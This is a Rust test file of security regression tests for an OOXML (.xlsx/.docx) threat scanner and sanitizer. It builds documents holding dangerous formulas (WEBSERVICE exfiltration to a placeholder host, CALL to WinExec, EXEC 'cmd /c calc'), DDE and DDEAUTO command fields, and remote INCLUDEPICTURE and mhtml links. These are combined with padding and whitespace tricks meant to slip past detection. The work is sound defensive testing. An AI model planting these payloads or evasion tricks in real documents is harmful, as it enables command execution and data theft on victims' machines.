// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms under AGPLv3 section 7: see LICENSE_ADDITIONAL_TERMS.md in the repository root.

//! Security regression tests for OOXML (`.xlsx` / `.docx`) X-Ray and sanitizer bypasses.

#![forbid(unsafe_code)]

use arca_container::InflateBudget;
use arca_container::zip::writer::{Compression, ZipWriter};
use arca_container::zip::{ZipArchive, ZipLimits};
use arca_xray::sanitize::{ActionKind, SanitizeOptions, sanitize};
use arca_xray::{ScanPolicy, ThreatKind, Verdict, scan_default};

const R_NS: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
const W_NS: &str = "http://schemas.openxmlformats.org/wordprocessingml/2006/main";
const SS_NS: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
const CT_DOCX: &str =
    "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml";
const CT_XLSX: &str = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml";
const CT_SHEET: &str = "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml";

fn build_zip(parts: &[(&str, &[u8])]) -> Result<Vec<u8>, String> {
    let mut w = ZipWriter::new();
    for (name, data) in parts {
        w.add(name, data, Compression::Deflated).map_err(|e| format!("zip add {name}: {e}"))?;
    }
    w.finish().map_err(|e| format!("zip finish: {e}"))
}

fn read_zip_text(archive: &[u8], member: &str) -> Result<String, String> {
    let zip = ZipArchive::parse(archive, ZipLimits::default()).map_err(|e| e.to_string())?;
    let entry = zip.entry(member).ok_or_else(|| format!("missing ZIP member: {member}"))?;
    let mut budget = InflateBudget::new(16 << 20, 100, 16 << 20);
    let bytes = zip.read(entry, &mut budget).map_err(|e| e.to_string())?;
    String::from_utf8(bytes).map_err(|e| e.to_string())
}

fn content_types(overrides: &[(&str, &str)]) -> String {
    let mut s = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/>"#,
    );
    for (part, ct) in overrides {
        s.push_str(&format!(r#"<Override PartName="{part}" ContentType="{ct}"/>"#));
    }
    s.push_str("</Types>");
    s
}

fn rels(items: &[(&str, &str, &str)]) -> String {
    let mut s = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">"#,
    );
    for (id, ty, target) in items {
        s.push_str(&format!(r#"<Relationship Id="{id}" Type="{R_NS}/{ty}" Target="{target}"/>"#));
    }
    s.push_str("</Relationships>");
    s
}

fn build_xlsx(defined_names_xml: &str, sheet_data_xml: &str) -> Result<Vec<u8>, String> {
    let ct =
        content_types(&[("/xl/workbook.xml", CT_XLSX), ("/xl/worksheets/sheet1.xml", CT_SHEET)]);
    let root_rels = rels(&[("rId1", "officeDocument", "xl/workbook.xml")]);
    let wb_rels = rels(&[("rId1", "worksheet", "worksheets/sheet1.xml")]);
    let wb = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><workbook xmlns="{SS_NS}" xmlns:r="{R_NS}"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>{defined_names_xml}</workbook>"#
    );
    let sheet = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><worksheet xmlns="{SS_NS}" xmlns:r="{R_NS}"><sheetData>{sheet_data_xml}</sheetData></worksheet>"#
    );
    build_zip(&[
        ("[Content_Types].xml", ct.as_bytes()),
        ("_rels/.rels", root_rels.as_bytes()),
        ("xl/workbook.xml", wb.as_bytes()),
        ("xl/_rels/workbook.xml.rels", wb_rels.as_bytes()),
        ("xl/worksheets/sheet1.xml", sheet.as_bytes()),
    ])
}

fn build_docx(body_xml: &str) -> Result<Vec<u8>, String> {
    let ct = content_types(&[("/word/document.xml", CT_DOCX)]);
    let root_rels = rels(&[("rId1", "officeDocument", "word/document.xml")]);
    let doc = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?><w:document xmlns:w="{W_NS}" xmlns:r="{R_NS}"><w:body>{body_xml}<w:sectPr/></w:body></w:document>"#
    );
    build_zip(&[
        ("[Content_Types].xml", ct.as_bytes()),
        ("_rels/.rels", root_rels.as_bytes()),
        ("word/document.xml", doc.as_bytes()),
    ])
}

fn complex_field(instr_runs: &[&str], cached_result: &str) -> String {
    let mut s = String::from(r#"<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>"#);
    for run in instr_runs {
        s.push_str(&format!(r#"<w:r><w:instrText xml:space="preserve">{run}</w:instrText></w:r>"#));
    }
    s.push_str(&format!(
        r#"<w:r><w:fldChar w:fldCharType="separate"/></w:r><w:r><w:t>{cached_result}</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>"#
    ));
    s
}

#[test]
fn xlsx_formula_whitespace_before_paren_is_detected_and_sanitized() -> Result<(), String> {
    // Use XML character references so XML 1.0 normalization preserves CR verbatim.
    let sheet = concat!(
        r#"<row r="1">"#,
        r#"<c r="A1"><f>WEBSERVICE&#10;("https://example.invalid/a")</f><v>0</v></c>"#,
        r#"<c r="B1"><f>CALL&#9;("kernel32","WinExec","JC","calc",0)</f><v>0</v></c>"#,
        r#"<c r="C1"><f>RTD&#13;("evil.progid","","x")</f><v>0</v></c>"#,
        r#"<c r="D1"><f>EXEC&#13;&#10;("cmd /c calc")</f><v>0</v></c>"#,
        r#"</row>"#,
    );
    let data = build_xlsx("", sheet)?;
    let report = scan_default(&data);

    if report.verdict != Verdict::ActiveContentNeutralized {
        return Err(format!(
            "expected ActiveContentNeutralized, got {:?}; findings={:?}",
            report.verdict, report.findings
        ));
    }
    for name in ["WEBSERVICE", "CALL", "RTD", "EXEC"] {
        let found = report.of_kind(ThreatKind::DangerousFormula).any(|f| f.detail.contains(name));
        if !found {
            return Err(format!(
                "missing DangerousFormula finding for {name}; got {:?}",
                report.findings
            ));
        }
    }

    let sanitized = sanitize(&data, &ScanPolicy::default(), &SanitizeOptions::default())
        .map_err(|e| e.to_string())?;
    let removed = sanitized.actions.iter().filter(|a| a.kind == ActionKind::RemovedFormula).count();
    if removed < 4 {
        return Err(format!(
            "expected >=4 RemovedFormula actions, got {removed}: {:?}",
            sanitized.actions
        ));
    }
    let clean_sheet = read_zip_text(&sanitized.bytes, "xl/worksheets/sheet1.xml")?;
    for name in ["WEBSERVICE", "CALL", "RTD", "EXEC"] {
        if clean_sheet.contains(name) {
            return Err(format!("sanitized sheet still contains {name}: {clean_sheet}"));
        }
    }
    Ok(())
}

#[test]
fn xlsx_formula_over_8192_utf8_bytes_reports_limit_or_detects() -> Result<(), String> {
    // 4,150 two-byte Cyrillic chars = 8,300 UTF-8 bytes (< 8,192 Unicode scalar values).
    // Split with XML entities so the truncation guard (`formula.len() < 8192`) drops the tail.
    let pad = "я".repeat(4_150);
    let sheet = format!(
        r#"<row r="1"><c r="A1"><f>&quot;{pad}&quot;&amp;WEBSERVICE(&quot;https://example.invalid/tail&quot;)</f><v>0</v></c></row>"#
    );
    let data = build_xlsx("", &sheet)?;
    let report = scan_default(&data);

    let detected =
        report.has(ThreatKind::ScanLimitReached) || report.has(ThreatKind::DangerousFormula);
    if !detected || report.verdict == Verdict::Clean {
        return Err(format!(
            "formula >8192 UTF-8 bytes silently dropped tail: verdict={:?}, findings={:?}",
            report.verdict, report.findings
        ));
    }
    Ok(())
}

#[test]
fn xlsx_formula_over_64_pipes_reports_limit_or_detects() -> Result<(), String> {
    // Each leading `|+` has an empty identifier before `|`, pushing the real DDE `|` past index 64.
    let prefix = "|+".repeat(65);
    let sheet =
        format!(r#"<row r="1"><c r="A1"><f>{prefix}cmd|'/c calc'!A0</f><v>0</v></c></row>"#);
    let data = build_xlsx("", &sheet)?;
    let report = scan_default(&data);

    let detected = report.has(ThreatKind::DdeFormula) || report.has(ThreatKind::ScanLimitReached);
    if !detected || report.verdict == Verdict::Clean {
        return Err(format!(
            "formula with >64 pipes bypassed DDE detection: verdict={:?}, findings={:?}",
            report.verdict, report.findings
        ));
    }
    Ok(())
}

#[test]
fn xlsx_defined_name_dangerous_formula_is_detected_and_sanitized() -> Result<(), String> {
    let defined_names = concat!(
        r#"<definedNames>"#,
        r#"<definedName name="Calc">WEBSERVICE("https://example.invalid/exfil")</definedName>"#,
        r#"<definedName name="NativeCall">CALL("kernel32","WinExec","JC","calc",0)</definedName>"#,
        r#"<definedName name="Safe">Sheet1!$A$1</definedName>"#,
        r#"</definedNames>"#,
    );
    let data = build_xlsx(defined_names, r#"<row r="1"><c r="A1"><v>1</v></c></row>"#)?;
    let report = scan_default(&data);

    if report.verdict != Verdict::ActiveContentNeutralized {
        return Err(format!(
            "expected ActiveContentNeutralized, got {:?}; findings={:?}",
            report.verdict, report.findings
        ));
    }
    for name in ["WEBSERVICE", "CALL"] {
        let found = report.of_kind(ThreatKind::DangerousFormula).any(|f| f.detail.contains(name));
        if !found {
            return Err(format!(
                "missing DangerousFormula finding for definedName containing {name}; got {:?}",
                report.findings
            ));
        }
    }

    let sanitized = sanitize(&data, &ScanPolicy::default(), &SanitizeOptions::default())
        .map_err(|e| e.to_string())?;
    let wb = read_zip_text(&sanitized.bytes, "xl/workbook.xml")?;
    for bad in ["WEBSERVICE", "CALL", r#"name="Calc""#, r#"name="NativeCall""#] {
        if wb.contains(bad) {
            return Err(format!("sanitized workbook.xml still contains {bad}: {wb}"));
        }
    }
    if !wb.contains(r#"name="Safe""#) {
        return Err(format!("sanitized workbook.xml dropped benign definedName Safe: {wb}"));
    }
    Ok(())
}

#[test]
fn xlsx_defined_name_cdata_external_ref_is_sanitized() -> Result<(), String> {
    let defined_names = r#"<definedNames><definedName name="ExtRef"><![CDATA[[external.xlsx]Sheet1!A1]]></definedName></definedNames>"#;
    let data = build_xlsx(defined_names, r#"<row r="1"><c r="A1"><v>1</v></c></row>"#)?;

    let sanitized = sanitize(&data, &ScanPolicy::default(), &SanitizeOptions::default())
        .map_err(|e| e.to_string())?;
    let wb = read_zip_text(&sanitized.bytes, "xl/workbook.xml")?;
    if wb.contains("external.xlsx") || wb.contains(r#"name="ExtRef""#) {
        return Err(format!("sanitized workbook.xml retained CDATA external ref: {wb}"));
    }
    let removed = sanitized
        .actions
        .iter()
        .any(|a| a.kind == ActionKind::RemovedElement && a.target.contains("ExtRef"));
    if !removed {
        return Err(format!(
            "expected RemovedElement action for ExtRef, got {:?}",
            sanitized.actions
        ));
    }
    Ok(())
}

#[test]
fn docx_field_padded_over_8192_bytes_reports_limit_or_detects() -> Result<(), String> {
    let pad = " ".repeat(8_192);

    let dde_doc = build_docx(&complex_field(&[&pad, r#"DDEAUTO cmd "/c calc""#], "ok"))?;
    let dde_report = scan_default(&dde_doc);
    let dde_detected =
        dde_report.has(ThreatKind::DdeField) || dde_report.has(ThreatKind::ScanLimitReached);
    if !dde_detected || dde_report.verdict == Verdict::Clean {
        return Err(format!(
            "padded DDEAUTO field bypassed detection: verdict={:?}, findings={:?}",
            dde_report.verdict, dde_report.findings
        ));
    }

    let inc_doc = build_docx(&complex_field(
        &[&pad, r#"INCLUDEPICTURE "https://example.invalid/px.png" \d"#],
        "ok",
    ))?;
    let inc_report = scan_default(&inc_doc);
    let inc_detected = inc_report.has(ThreatKind::RemoteFieldInclude)
        || inc_report.has(ThreatKind::ExternalImage)
        || inc_report.has(ThreatKind::ScanLimitReached);
    if !inc_detected || inc_report.verdict == Verdict::Clean {
        return Err(format!(
            "padded INCLUDEPICTURE field bypassed detection: verdict={:?}, findings={:?}",
            inc_report.verdict, inc_report.findings
        ));
    }
    Ok(())
}

#[test]
fn docx_hyperlink_field_over_64_switches_reports_limit_or_detects() -> Result<(), String> {
    let switches = r"\m ".repeat(64);
    let instr = format!(r#" HYPERLINK {switches}"mhtml:https://example.invalid/x.html" "#);
    let data = build_docx(&complex_field(&[&instr], "link"))?;
    let report = scan_default(&data);

    let detected =
        report.has(ThreatKind::DangerousProtocolUri) || report.has(ThreatKind::ScanLimitReached);
    if !detected || report.verdict == Verdict::Clean {
        return Err(format!(
            "HYPERLINK with 64 leading switches bypassed detection: verdict={:?}, findings={:?}",
            report.verdict, report.findings
        ));
    }
    Ok(())
}
